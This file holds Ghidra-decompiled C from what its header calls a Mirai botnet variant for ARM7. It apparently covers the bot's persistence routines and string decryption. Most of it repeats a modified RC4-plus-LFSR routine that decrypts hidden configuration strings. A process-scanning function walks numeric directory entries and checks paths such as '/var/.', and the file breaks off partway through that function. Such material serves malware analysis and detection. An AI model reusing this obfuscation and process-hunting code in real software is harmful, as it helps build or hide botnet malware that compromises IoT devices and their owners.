/*
 * Wowowcow Mirai ARM7 v5 (b17fb91f) — Cron, Systemd, Supervisord, Watchdog & RC4+LFSR persistence routines
 * Auto-extracted clean module from Ghidra decompilation (no libc/glibc noise)
 */

// ---------------------------------------------------------
// Function: FUN_0003b394 @ 0003b394
// ---------------------------------------------------------

void FUN_0003b394(int param_1)

{
  short sVar1;
  byte bVar2;
  byte bVar3;
  uint uVar4;
  uint uVar5;
  char *pcVar6;
  uint uVar7;
  int iVar8;
  byte bVar9;
  undefined4 *puVar10;
  char cVar11;
  byte *pbVar12;
  uint uVar13;
  undefined1 auStack_238 [272];
  byte abStack_128 [260];
  
  iVar8 = DAT_0009224c;
  pcVar6 = (char *)(DAT_0009224c + param_1 * 8 + 6);
  if (*pcVar6 != '\0') {
    return;
  }
  FUN_0003b4d0(auStack_238);
  puVar10 = (undefined4 *)(iVar8 + param_1 * 8);
  pbVar12 = (byte *)*puVar10;
  uVar13 = (uint)*(ushort *)(puVar10 + 1);
  FUN_00037950(abStack_128,auStack_238,0x100);
  if (uVar13 != 0) {
    iVar8 = 0;
    bVar9 = 0;
    cVar11 = '\0';
    uVar4 = 1;
    do {
      iVar8 = (iVar8 + 1) % 0x100;
      bVar2 = abStack_128[iVar8];
      bVar9 = bVar2 + bVar9;
      sVar1 = (short)iVar8 + (ushort)bVar9;
      sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
      bVar3 = abStack_128[sVar1];
      abStack_128[iVar8] = abStack_128[bVar9];
      cVar11 = bVar3 + cVar11;
      abStack_128[bVar9] = bVar2;
      uVar5 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
      if (-1 < (int)uVar4) {
        uVar5 = uVar4 >> 0x1f | uVar4 << 1;
      }
      uVar4 = uVar5;
      uVar13 = uVar13 - 1;
      uVar5 = abStack_128
              [(uint)abStack_128[(byte)(cVar11 + bVar9)] + (uint)abStack_128[sVar1] & 0xff] ^ uVar4;
      uVar7 = uVar5 & 0xff;
      *pbVar12 = *pbVar12 ^ (byte)(uVar7 >> 4) ^ ((byte)(uVar5 << 3) | (byte)(uVar7 >> 5));
      pbVar12 = pbVar12 + 1;
    } while (uVar13 != 0);
  }
  *pcVar6 = '\x01';
  return;
}

// ---------------------------------------------------------
// Function: FUN_0003b8b0 @ 0003b8b0
// ---------------------------------------------------------

undefined4 FUN_0003b8b0(int param_1,uint *param_2)

{
  short sVar1;
  byte bVar2;
  byte bVar3;
  int iVar4;
  undefined4 *puVar5;
  uint uVar6;
  uint uVar7;
  int iVar8;
  int iVar9;
  byte bVar10;
  char *pcVar11;
  uint uVar12;
  char cVar13;
  uint uVar14;
  byte *pbVar15;
  undefined1 auStack_238 [272];
  byte abStack_128 [260];
  
  iVar4 = DAT_0009224c;
  iVar8 = DAT_0009224c + param_1 * 8;
  pcVar11 = (char *)(iVar8 + 6);
  if (*pcVar11 != '\0') {
    FUN_0003b4d0(auStack_238);
    puVar5 = (undefined4 *)(iVar4 + param_1 * 8);
    pbVar15 = (byte *)*puVar5;
    uVar14 = (uint)*(ushort *)(puVar5 + 1);
    FUN_00037950(abStack_128,auStack_238,0x100);
    if (uVar14 != 0) {
      iVar9 = 0;
      bVar10 = 0;
      cVar13 = '\0';
      uVar6 = 1;
      do {
        iVar9 = (iVar9 + 1) % 0x100;
        bVar2 = abStack_128[iVar9];
        bVar10 = bVar2 + bVar10;
        sVar1 = (short)iVar9 + (ushort)bVar10;
        sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
        bVar3 = abStack_128[sVar1];
        abStack_128[iVar9] = abStack_128[bVar10];
        cVar13 = bVar3 + cVar13;
        abStack_128[bVar10] = bVar2;
        uVar7 = (uVar6 >> 0x1f | uVar6 << 1) ^ 0xd800a4;
        if (-1 < (int)uVar6) {
          uVar7 = uVar6 >> 0x1f | uVar6 << 1;
        }
        uVar14 = uVar14 - 1;
        uVar6 = abStack_128
                [(uint)abStack_128[(byte)(cVar13 + bVar10)] + (uint)abStack_128[sVar1] & 0xff] ^
                uVar7;
        uVar12 = uVar6 & 0xff;
        *pbVar15 = *pbVar15 ^ (byte)(uVar12 >> 4) ^ ((byte)(uVar6 << 3) | (byte)(uVar12 >> 5));
        uVar6 = uVar7;
        pbVar15 = pbVar15 + 1;
      } while (uVar14 != 0);
    }
    *pcVar11 = '\0';
  }
  if (param_2 != (uint *)0x0) {
    *param_2 = (uint)*(ushort *)(iVar8 + 4);
  }
  return *(undefined4 *)(iVar4 + param_1 * 8);
}

// ---------------------------------------------------------
// Function: FUN_0003ba18 @ 0003ba18
// ---------------------------------------------------------

undefined4 FUN_0003ba18(int param_1)

{
  short sVar1;
  byte bVar2;
  byte bVar3;
  int iVar4;
  undefined4 *puVar5;
  uint uVar6;
  uint uVar7;
  undefined4 uVar8;
  char *pcVar9;
  uint uVar10;
  int iVar11;
  byte bVar12;
  char cVar13;
  uint uVar14;
  byte *pbVar15;
  undefined1 auStack_238 [272];
  byte abStack_128 [260];
  
  iVar4 = DAT_0009224c;
  pcVar9 = (char *)(DAT_0009224c + param_1 * 8 + 6);
  if (*pcVar9 != '\0') {
    FUN_0003b4d0(auStack_238);
    puVar5 = (undefined4 *)(iVar4 + param_1 * 8);
    pbVar15 = (byte *)*puVar5;
    uVar14 = (uint)*(ushort *)(puVar5 + 1);
    FUN_00037950(abStack_128,auStack_238,0x100);
    if (uVar14 != 0) {
      iVar11 = 0;
      bVar12 = 0;
      cVar13 = '\0';
      uVar6 = 1;
      do {
        iVar11 = (iVar11 + 1) % 0x100;
        bVar2 = abStack_128[iVar11];
        bVar12 = bVar2 + bVar12;
        sVar1 = (short)iVar11 + (ushort)bVar12;
        sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
        bVar3 = abStack_128[sVar1];
        abStack_128[iVar11] = abStack_128[bVar12];
        cVar13 = bVar3 + cVar13;
        abStack_128[bVar12] = bVar2;
        uVar7 = (uVar6 >> 0x1f | uVar6 << 1) ^ 0xd800a4;
        if (-1 < (int)uVar6) {
          uVar7 = uVar6 >> 0x1f | uVar6 << 1;
        }
        uVar6 = uVar7;
        uVar14 = uVar14 - 1;
        uVar7 = abStack_128
                [(uint)abStack_128[(byte)(cVar13 + bVar12)] + (uint)abStack_128[sVar1] & 0xff] ^
                uVar6;
        uVar10 = uVar7 & 0xff;
        *pbVar15 = *pbVar15 ^ (byte)(uVar10 >> 4) ^ ((byte)(uVar7 << 3) | (byte)(uVar10 >> 5));
        pbVar15 = pbVar15 + 1;
      } while (uVar14 != 0);
    }
    *pcVar9 = '\0';
  }
  uVar8 = FUN_00058624(*(undefined4 *)(iVar4 + param_1 * 8),&DAT_0001527e);
  FUN_0003b394(param_1);
  return uVar8;
}

// ---------------------------------------------------------
// Function: FUN_00047e20 @ 00047e20
// ---------------------------------------------------------

void FUN_00047e20(undefined4 param_1,int param_2)

{
  short sVar1;
  byte bVar2;
  byte bVar3;
  uint uVar4;
  uint uVar5;
  undefined4 uVar6;
  int iVar7;
  uint uVar8;
  int iVar9;
  byte bVar10;
  char cVar11;
  uint uVar12;
  byte *pbVar13;
  undefined1 auStack_438 [512];
  undefined1 auStack_238 [272];
  byte abStack_128 [260];
  
  FUN_00069918(auStack_438,0,0x200);
  iVar7 = DAT_0009224c;
  if (*(char *)(DAT_0009224c + 0x86) != '\0') {
    FUN_0003b4d0(auStack_238);
    uVar12 = (uint)*(ushort *)(iVar7 + 0x84);
    pbVar13 = *(byte **)(iVar7 + 0x80);
    FUN_00037950(abStack_128,auStack_238,0x100);
    if (uVar12 != 0) {
      iVar9 = 0;
      bVar10 = 0;
      cVar11 = '\0';
      uVar4 = 1;
      do {
        iVar9 = (iVar9 + 1) % 0x100;
        bVar2 = abStack_128[iVar9];
        bVar10 = bVar2 + bVar10;
        sVar1 = (short)iVar9 + (ushort)bVar10;
        sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
        bVar3 = abStack_128[sVar1];
        abStack_128[iVar9] = abStack_128[bVar10];
        cVar11 = bVar3 + cVar11;
        abStack_128[bVar10] = bVar2;
        uVar5 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
        if (-1 < (int)uVar4) {
          uVar5 = uVar4 >> 0x1f | uVar4 << 1;
        }
        uVar4 = uVar5;
        uVar12 = uVar12 - 1;
        uVar5 = abStack_128
                [(uint)abStack_128[(byte)(cVar11 + bVar10)] + (uint)abStack_128[sVar1] & 0xff] ^
                uVar4;
        uVar8 = uVar5 & 0xff;
        *pbVar13 = *pbVar13 ^ (byte)(uVar8 >> 4) ^ ((byte)(uVar5 << 3) | (byte)(uVar8 >> 5));
        pbVar13 = pbVar13 + 1;
      } while (uVar12 != 0);
    }
    *(undefined1 *)(iVar7 + 0x86) = 0;
  }
  uVar6 = FUN_00069df4(auStack_438,*(undefined4 *)(iVar7 + 0x80));
  FUN_00069a20(uVar6,param_1);
  if (*(char *)(iVar7 + 0xc6) != '\0') {
    FUN_0003b4d0(auStack_238);
    uVar12 = (uint)*(ushort *)(iVar7 + 0xc4);
    pbVar13 = *(byte **)(iVar7 + 0xc0);
    FUN_00037950(abStack_128,auStack_238,0x100);
    if (uVar12 != 0) {
      iVar9 = 0;
      bVar10 = 0;
      cVar11 = '\0';
      uVar4 = 1;
      do {
        iVar9 = (iVar9 + 1) % 0x100;
        bVar2 = abStack_128[iVar9];
        bVar10 = bVar2 + bVar10;
        sVar1 = (short)iVar9 + (ushort)bVar10;
        sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
        bVar3 = abStack_128[sVar1];
        abStack_128[iVar9] = abStack_128[bVar10];
        cVar11 = bVar3 + cVar11;
        abStack_128[bVar10] = bVar2;
        uVar5 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
        if (-1 < (int)uVar4) {
          uVar5 = uVar4 >> 0x1f | uVar4 << 1;
        }
        uVar4 = uVar5;
        uVar12 = uVar12 - 1;
        uVar5 = abStack_128
                [(uint)abStack_128[(byte)(cVar11 + bVar10)] + (uint)abStack_128[sVar1] & 0xff] ^
                uVar4;
        uVar8 = uVar5 & 0xff;
        *pbVar13 = *pbVar13 ^ (byte)(uVar8 >> 4) ^ ((byte)(uVar5 << 3) | (byte)(uVar8 >> 5));
        pbVar13 = pbVar13 + 1;
      } while (uVar12 != 0);
    }
    *(undefined1 *)(iVar7 + 0xc6) = 0;
  }
  FUN_00069a20(auStack_438,*(undefined4 *)(iVar7 + 0xc0));
  iVar7 = FUN_0006a0a8();
  auStack_438[iVar7] = 0;
  iVar7 = FUN_00061e70(auStack_438,0);
  if (iVar7 != -1) {
    uVar4 = FUN_0006b950(iVar7,param_2 + 0x2010,0xfff);
    FUN_0006b6d4(iVar7);
    uVar4 = uVar4 & ~((int)uVar4 >> 0x1f);
    uVar12 = 0xfff;
    if (uVar4 < 0xfff) {
      uVar12 = uVar4;
    }
    *(uint *)(param_2 + 0x200c) = uVar12;
    *(undefined1 *)(param_2 + 0x2010 + uVar12) = 0;
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_00048104 @ 00048104
// ---------------------------------------------------------

void FUN_00048104(void)

{
  short sVar1;
  byte bVar2;
  byte bVar3;
  uint uVar4;
  int *piVar5;
  int iVar6;
  int iVar7;
  undefined4 uVar8;
  undefined4 *puVar9;
  int iVar10;
  byte bVar11;
  char cVar12;
  undefined1 *puVar13;
  int iVar14;
  undefined1 *puVar15;
  uint uVar16;
  undefined1 *puVar17;
  bool bVar18;
  uint uVar19;
  byte *pbVar20;
  uint uVar21;
  byte *pbVar22;
  undefined8 uVar23;
  int local_3848;
  int local_3844;
  uint local_3840;
  undefined1 auStack_383c [4096];
  undefined1 auStack_283c [4096];
  uint local_183c;
  undefined1 local_1838 [4096];
  undefined1 auStack_838 [512];
  undefined2 local_638;
  byte abStack_438 [512];
  byte abStack_238 [272];
  byte abStack_128 [260];
  
  iVar14 = (int)DAT_00092250;
  if (DAT_00092250 != (int *)0x0) {
    do {
      iVar14 = *(int *)(iVar14 + 4);
      thunk_FUN_000623e0();
    } while (iVar14 != 0);
  }
  DAT_00092250 = (int *)0x0;
  uVar23 = FUN_0006b670();
  iVar14 = DAT_0009224c;
  DAT_000922ac = (undefined4)((ulonglong)uVar23 >> 0x20);
  DAT_000922a8 = (undefined4)uVar23;
  if (*(char *)(DAT_0009224c + 0x86) != '\0') {
    FUN_0003b4d0(&local_3848);
    uVar21 = (uint)*(ushort *)(iVar14 + 0x84);
    pbVar20 = *(byte **)(iVar14 + 0x80);
    FUN_00037950(abStack_438,&local_3848,0x100);
    if (uVar21 != 0) {
      iVar10 = 0;
      bVar11 = 0;
      cVar12 = '\0';
      uVar4 = 1;
      do {
        iVar10 = (iVar10 + 1) % 0x100;
        bVar2 = abStack_438[iVar10];
        bVar11 = bVar2 + bVar11;
        sVar1 = (short)iVar10 + (ushort)bVar11;
        sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
        bVar3 = abStack_438[sVar1];
        abStack_438[iVar10] = abStack_438[bVar11];
        cVar12 = bVar3 + cVar12;
        abStack_438[bVar11] = bVar2;
        uVar16 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
        if (-1 < (int)uVar4) {
          uVar16 = uVar4 >> 0x1f | uVar4 << 1;
        }
        uVar21 = uVar21 - 1;
        uVar4 = abStack_438
                [(uint)abStack_438[(byte)(cVar12 + bVar11)] + (uint)abStack_438[sVar1] & 0xff] ^
                uVar16;
        uVar19 = uVar4 & 0xff;
        *pbVar20 = *pbVar20 ^ (byte)(uVar19 >> 4) ^ ((byte)(uVar4 << 3) | (byte)(uVar19 >> 5));
        pbVar20 = pbVar20 + 1;
        uVar4 = uVar16;
      } while (uVar21 != 0);
    }
    *(undefined1 *)(iVar14 + 0x86) = 0;
    uVar23 = CONCAT44(DAT_000922ac,DAT_000922a8);
  }
  DAT_000922ac = (undefined4)((ulonglong)uVar23 >> 0x20);
  DAT_000922a8 = (undefined4)uVar23;
  iVar14 = FUN_0006179c(*(undefined4 *)(iVar14 + 0x80));
  if (iVar14 != 0) {
LAB_000482dc:
    iVar10 = FUN_000617ec(iVar14);
    if (iVar10 != 0) {
      pbVar20 = (byte *)(iVar10 + 0x13);
      if (*pbVar20 - 0x30 < 10) {
        iVar10 = FUN_00068b80(pbVar20);
        for (piVar5 = DAT_00092250; piVar5 != (int *)0x0; piVar5 = (int *)piVar5[1]) {
          if (*piVar5 == iVar10) goto LAB_000482dc;
        }
        FUN_00069918(&local_3848,0,0x3010);
        iVar6 = FUN_0004909c(pbVar20,&local_3848);
        if ((((iVar6 != 0) && (iVar6 = FUN_00069db4(auStack_383c,&DAT_0008ebe8), iVar6 != 0)) &&
            (iVar6 = FUN_000693f8(auStack_383c,"/var/.",6), iVar6 != 0)) &&
           (iVar6 = FUN_0006a570(auStack_383c,&DAT_000124cb), iVar6 == 0)) {
          if ((local_3840 & 2) != 0) {
            local_3844 = local_3844 + 1;
          }
          if ((local_3840 & 4) != 0) {
            local_3844 = local_3844 + 1;
          }
          if ((local_3840 & 1) != 0) {
            local_3844 = local_3844 + 1;
          }
          iVar7 = FUN_0006b820();
          iVar6 = iVar7;
          if (iVar7 == 0) {
            iVar6 = local_3848;
          }
          if (iVar7 == 0 && iVar6 == 1) {
            uVar8 = FUN_0006a0a8(&DAT_0008cbe4);
            iVar6 = FUN_0006a160(auStack_283c,&DAT_0008cbe4,uVar8);
            if (iVar6 != 0) {
              local_3844 = local_3844 + 1;
            }
          }
          FUN_00069918((int)&local_638 + 1,0,0x1ff);
          FUN_00069918(auStack_838,0,0x200);
          FUN_00069918(abStack_438,0,0x200);
          iVar6 = DAT_0009224c;
          if (*(char *)(DAT_0009224c + 0x86) != '\0') {
            FUN_0003b4d0(abStack_238);
            uVar21 = (uint)*(ushort *)(iVar6 + 0x84);
            pbVar22 = *(byte **)(iVar6 + 0x80);
            FUN_00037950(abStack_128,abStack_238,0x100);
            if (uVar21 != 0) {
              iVar7 = 0;
              bVar11 = 0;
              cVar12 = '\0';
              uVar4 = 1;
              do {
                iVar7 = (iVar7 + 1) % 0x100;
                bVar2 = abStack_128[iVar7];
                bVar11 = bVar2 + bVar11;
                sVar1 = (short)iVar7 + (ushort)bVar11;
                sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
                cVar12 = abStack_128[sVar1] + cVar12;
                abStack_128[iVar7] = abStack_128[bVar11];
                abStack_128[bVar11] = bVar2;
                uVar16 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
                if (-1 < (int)uVar4) {
                  uVar16 = uVar4 >> 0x1f | uVar4 << 1;
                }
                uVar21 = uVar21 - 1;
                uVar4 = (abStack_128
                         [(uint)abStack_128[(byte)(cVar12 + bVar11)] + (uint)abStack_128[sVar1] &
                          0xff] ^ uVar16) & 0xff;
                *pbVar22 = *pbVar22 ^ (byte)(uVar4 >> 4) ^
                           ((byte)((abStack_128
                                    [(uint)abStack_128[(byte)(cVar12 + bVar11)] +
                                     (uint)abStack_128[sVar1] & 0xff] ^ uVar16) << 3) |
                           (byte)(uVar4 >> 5));
                pbVar22 = pbVar22 + 1;
                uVar4 = uVar16;
              } while (uVar21 != 0);
            }
            *(undefined1 *)(iVar6 + 0x86) = 0;
          }
          uVar8 = FUN_00069df4(abStack_438,*(undefined4 *)(iVar6 + 0x80));
          FUN_00069a20(uVar8,pbVar20);
          if (*(char *)(iVar6 + 0xee) != '\0') {
            FUN_0003b4d0(abStack_238);
            uVar21 = (uint)*(ushort *)(iVar6 + 0xec);
            pbVar22 = *(byte **)(iVar6 + 0xe8);
            FUN_00037950(abStack_128,abStack_238,0x100);
            if (uVar21 != 0) {
              iVar7 = 0;
              bVar11 = 0;
              cVar12 = '\0';
              uVar4 = 1;
              do {
                iVar7 = (iVar7 + 1) % 0x100;
                bVar2 = abStack_128[iVar7];
                bVar11 = bVar2 + bVar11;
                sVar1 = (short)iVar7 + (ushort)bVar11;
                sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
                cVar12 = abStack_128[sVar1] + cVar12;
                abStack_128[iVar7] = abStack_128[bVar11];
                abStack_128[bVar11] = bVar2;
                uVar16 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
                if (-1 < (int)uVar4) {
                  uVar16 = uVar4 >> 0x1f | uVar4 << 1;
                }
                uVar21 = uVar21 - 1;
                uVar4 = (abStack_128
                         [(uint)abStack_128[(byte)(cVar12 + bVar11)] + (uint)abStack_128[sVar1] &
                          0xff] ^ uVar16) & 0xff;
                *pbVar22 = *pbVar22 ^ (byte)(uVar4 >> 4) ^
                           ((byte)((abStack_128
                                    [(uint)abStack_128[(byte)(cVar12 + bVar11)] +
                                     (uint)abStack_128[sVar1] & 0xff] ^ uVar16) << 3) |
                           (byte)(uVar4 >> 5));
                pbVar22 = pbVar22 + 1;
                uVar4 = uVar16;
              } while (uVar21 != 0);
            }
            *(undefined1 *)(iVar6 + 0xee) = 0;
          }
          FUN_00069a20(abStack_438,*(undefined4 *)(iVar6 + 0xe8));
          iVar6 = FUN_0006179c();
          if (iVar6 != 0) {
            bVar18 = false;
            iVar7 = FUN_000617ec(iVar6);
            while (iVar7 != 0) {
              bVar18 = (bool)(*(byte *)(iVar7 + 0x13) - 0x30 < 10 | bVar18);
              iVar7 = FUN_000617ec(iVar6);
            }
            FUN_00061748(iVar6);
            iVar6 = DAT_0009224c;
            if (bVar18) {
              local_638._0_1_ = 0;
              if (*(char *)(DAT_0009224c + 0x86) != '\0') {
                FUN_0003b4d0(abStack_438);
                uVar21 = (uint)*(ushort *)(iVar6 + 0x84);
                pbVar22 = *(byte **)(iVar6 + 0x80);
                FUN_00037950(abStack_238,abStack_438,0x100);
                if (uVar21 != 0) {
                  iVar7 = 0;
                  bVar11 = 0;
                  cVar12 = '\0';
                  uVar4 = 1;
                  do {
                    iVar7 = (iVar7 + 1) % 0x100;
                    bVar2 = abStack_238[iVar7];
                    bVar11 = bVar2 + bVar11;
                    sVar1 = (short)iVar7 + (ushort)bVar11;
                    sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
                    cVar12 = abStack_238[sVar1] + cVar12;
                    abStack_238[iVar7] = abStack_238[bVar11];
                    abStack_238[bVar11] = bVar2;
                    uVar16 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
                    if (-1 < (int)uVar4) {
                      uVar16 = uVar4 >> 0x1f | uVar4 << 1;
                    }
                    uVar21 = uVar21 - 1;
                    uVar4 = (abStack_238
                             [(uint)abStack_238[(byte)(cVar12 + bVar11)] + (uint)abStack_238[sVar1]
                              & 0xff] ^ uVar16) & 0xff;
                    *pbVar22 = *pbVar22 ^ (byte)(uVar4 >> 4) ^
                               ((byte)((abStack_238
                                        [(uint)abStack_238[(byte)(cVar12 + bVar11)] +
                                         (uint)abStack_238[sVar1] & 0xff] ^ uVar16) << 3) |
                               (byte)(uVar4 >> 5));
                    pbVar22 = pbVar22 + 1;
                    uVar4 = uVar16;
                  } while (uVar21 != 0);
                }
                *(undefined1 *)(iVar6 + 0x86) = 0;
              }
              uVar8 = FUN_00069df4(&local_638,*(undefined4 *)(iVar6 + 0x80));
              FUN_00069a20(uVar8,pbVar20);
              if (*(char *)(iVar6 + 0xee) != '\0') {
                FUN_0003b4d0(abStack_438);
                uVar21 = (uint)*(ushort *)(iVar6 + 0xec);
                pbVar22 = *(byte **)(iVar6 + 0xe8);
                FUN_00037950(abStack_238,abStack_438,0x100);
                if (uVar21 != 0) {
                  iVar7 = 0;
                  bVar11 = 0;
                  cVar12 = '\0';
                  uVar4 = 1;
                  do {
                    iVar7 = (iVar7 + 1) % 0x100;
                    bVar2 = abStack_238[iVar7];
                    bVar11 = bVar2 + bVar11;
                    sVar1 = (short)iVar7 + (ushort)bVar11;
                    sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
                    cVar12 = abStack_238[sVar1] + cVar12;
                    abStack_238[iVar7] = abStack_238[bVar11];
                    abStack_238[bVar11] = bVar2;
                    uVar16 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
                    if (-1 < (int)uVar4) {
                      uVar16 = uVar4 >> 0x1f | uVar4 << 1;
                    }
                    uVar21 = uVar21 - 1;
                    uVar4 = (abStack_238
                             [(uint)abStack_238[(byte)(cVar12 + bVar11)] + (uint)abStack_238[sVar1]
                              & 0xff] ^ uVar16) & 0xff;
                    *pbVar22 = *pbVar22 ^ (byte)(uVar4 >> 4) ^
                               ((byte)((abStack_238
                                        [(uint)abStack_238[(byte)(cVar12 + bVar11)] +
                                         (uint)abStack_238[sVar1] & 0xff] ^ uVar16) << 3) |
                               (byte)(uVar4 >> 5));
                    pbVar22 = pbVar22 + 1;
                    uVar4 = uVar16;
                  } while (uVar21 != 0);
                }
                *(undefined1 *)(iVar6 + 0xee) = 0;
              }
              FUN_00069a20(&local_638,*(undefined4 *)(iVar6 + 0xe8));
              iVar6 = FUN_0006a0a8();
              *(undefined2 *)((int)&local_638 + iVar6) = 0x2f;
              iVar6 = FUN_0006a0a8(&local_638);
              *(undefined2 *)((int)&local_638 + iVar6) = 0x30;
              puVar9 = (undefined4 *)FUN_00061db4();
              *puVar9 = 0;
              iVar7 = FUN_0006b984(&local_638,auStack_838,0x1ff);
              iVar6 = DAT_0009224c;
              if (iVar7 < 1) {
                local_638._0_1_ = 0;
                if (*(char *)(DAT_0009224c + 0x86) != '\0') {
                  FUN_0003b4d0(abStack_438);
                  uVar21 = (uint)*(ushort *)(iVar6 + 0x84);
                  pbVar22 = *(byte **)(iVar6 + 0x80);
                  FUN_00037950(abStack_238,abStack_438,0x100);
                  if (uVar21 != 0) {
                    iVar7 = 0;
                    bVar11 = 0;
                    cVar12 = '\0';
                    uVar4 = 1;
                    do {
                      iVar7 = (iVar7 + 1) % 0x100;
                      bVar2 = abStack_238[iVar7];
                      bVar11 = bVar2 + bVar11;
                      sVar1 = (short)iVar7 + (ushort)bVar11;
                      sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
                      cVar12 = abStack_238[sVar1] + cVar12;
                      abStack_238[iVar7] = abStack_238[bVar11];
                      abStack_238[bVar11] = bVar2;
                      uVar16 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
                      if (-1 < (int)uVar4) {
                        uVar16 = uVar4 >> 0x1f | uVar4 << 1;
                      }
                      uVar21 = uVar21 - 1;
                      uVar4 = (abStack_238
                               [(uint)abStack_238[(byte)(cVar12 + bVar11)] +
                                (uint)abStack_238[sVar1] & 0xff] ^ uVar16) & 0xff;
                      *pbVar22 = *pbVar22 ^ (byte)(uVar4 >> 4) ^
                                 ((byte)((abStack_238
                                          [(uint)abStack_238[(byte)(cVar12 + bVar11)] +
                                           (uint)abStack_238[sVar1] & 0xff] ^ uVar16) << 3) |
                                 (byte)(uVar4 >> 5));
                      pbVar22 = pbVar22 + 1;
                      uVar4 = uVar16;
                    } while (uVar21 != 0);
                  }
                  *(undefined1 *)(iVar6 + 0x86) = 0;
                }
                uVar8 = FUN_00069df4(&local_638,*(undefined4 *)(iVar6 + 0x80));
                FUN_00069a20(uVar8,pbVar20);
                if (*(char *)(iVar6 + 0xee) != '\0') {
                  FUN_0003b4d0(abStack_438);
                  uVar21 = (uint)*(ushort *)(iVar6 + 0xec);
                  pbVar22 = *(byte **)(iVar6 + 0xe8);
                  FUN_00037950(abStack_238,abStack_438,0x100);
                  if (uVar21 != 0) {
                    iVar7 = 0;
                    bVar11 = 0;
                    cVar12 = '\0';
                    uVar4 = 1;
                    do {
                      iVar7 = (iVar7 + 1) % 0x100;
                      bVar2 = abStack_238[iVar7];
                      bVar11 = bVar2 + bVar11;
                      sVar1 = (short)iVar7 + (ushort)bVar11;
                      sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
                      cVar12 = abStack_238[sVar1] + cVar12;
                      abStack_238[iVar7] = abStack_238[bVar11];
                      abStack_238[bVar11] = bVar2;
                      uVar16 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
                      if (-1 < (int)uVar4) {
                        uVar16 = uVar4 >> 0x1f | uVar4 << 1;
                      }
                      uVar21 = uVar21 - 1;
                      uVar4 = (abStack_238
                               [(uint)abStack_238[(byte)(cVar12 + bVar11)] +
                                (uint)abStack_238[sVar1] & 0xff] ^ uVar16) & 0xff;
                      *pbVar22 = *pbVar22 ^ (byte)(uVar4 >> 4) ^
                                 ((byte)((abStack_238
                                          [(uint)abStack_238[(byte)(cVar12 + bVar11)] +
                                           (uint)abStack_238[sVar1] & 0xff] ^ uVar16) << 3) |
                                 (byte)(uVar4 >> 5));
                      pbVar22 = pbVar22 + 1;
                      uVar4 = uVar16;
                    } while (uVar21 != 0);
                  }
                  *(undefined1 *)(iVar6 + 0xee) = 0;
                }
                FUN_00069a20(&local_638,*(undefined4 *)(iVar6 + 0xe8));
                iVar6 = FUN_0006a0a8();
                *(undefined2 *)((int)&local_638 + iVar6) = 0x2f;
                iVar6 = FUN_0006a0a8(&local_638);
                *(undefined2 *)((int)&local_638 + iVar6) = 0x31;
                *puVar9 = 0;
                iVar7 = FUN_0006b984(&local_638,auStack_838,0x1ff);
                if (iVar7 < 1) goto LAB_00048f58;
              }
              iVar6 = DAT_0009224c;
              auStack_838[iVar7] = 0;
              if (*(char *)(DAT_0009224c + 0x126) != '\0') {
                FUN_0003b4d0(abStack_438);
                pbVar22 = *(byte **)(iVar6 + 0x120);
                uVar21 = (uint)*(ushort *)(iVar6 + 0x124);
                FUN_00037950(abStack_238,abStack_438,0x100);
                if (uVar21 != 0) {
                  iVar7 = 0;
                  bVar11 = 0;
                  cVar12 = '\0';
                  uVar4 = 1;
                  do {
                    iVar7 = (iVar7 + 1) % 0x100;
                    bVar2 = abStack_238[iVar7];
                    bVar11 = bVar2 + bVar11;
                    sVar1 = (short)iVar7 + (ushort)bVar11;
                    sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
                    cVar12 = abStack_238[sVar1] + cVar12;
                    abStack_238[iVar7] = abStack_238[bVar11];
                    abStack_238[bVar11] = bVar2;
                    uVar16 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
                    if (-1 < (int)uVar4) {
                      uVar16 = uVar4 >> 0x1f | uVar4 << 1;
                    }
                    uVar21 = uVar21 - 1;
                    uVar4 = (abStack_238
                             [(uint)abStack_238[(byte)(cVar12 + bVar11)] + (uint)abStack_238[sVar1]
                              & 0xff] ^ uVar16) & 0xff;
                    *pbVar22 = *pbVar22 ^ (byte)(uVar4 >> 4) ^
                               ((byte)((abStack_238
                                        [(uint)abStack_238[(byte)(cVar12 + bVar11)] +
                                         (uint)abStack_238[sVar1] & 0xff] ^ uVar16) << 3) |
                               (byte)(uVar4 >> 5));
                    pbVar22 = pbVar22 + 1;
                    uVar4 = uVar16;
                  } while (uVar21 != 0);
                }
                *(undefined1 *)(iVar6 + 0x126) = 0;
              }
              iVar6 = FUN_0006a160(auStack_838,*(undefined4 *)(iVar6 + 0x120),5);
              if (iVar6 != 0) {
                local_3844 = local_3844 + 1;
              }
            }
          }
LAB_00048f58:
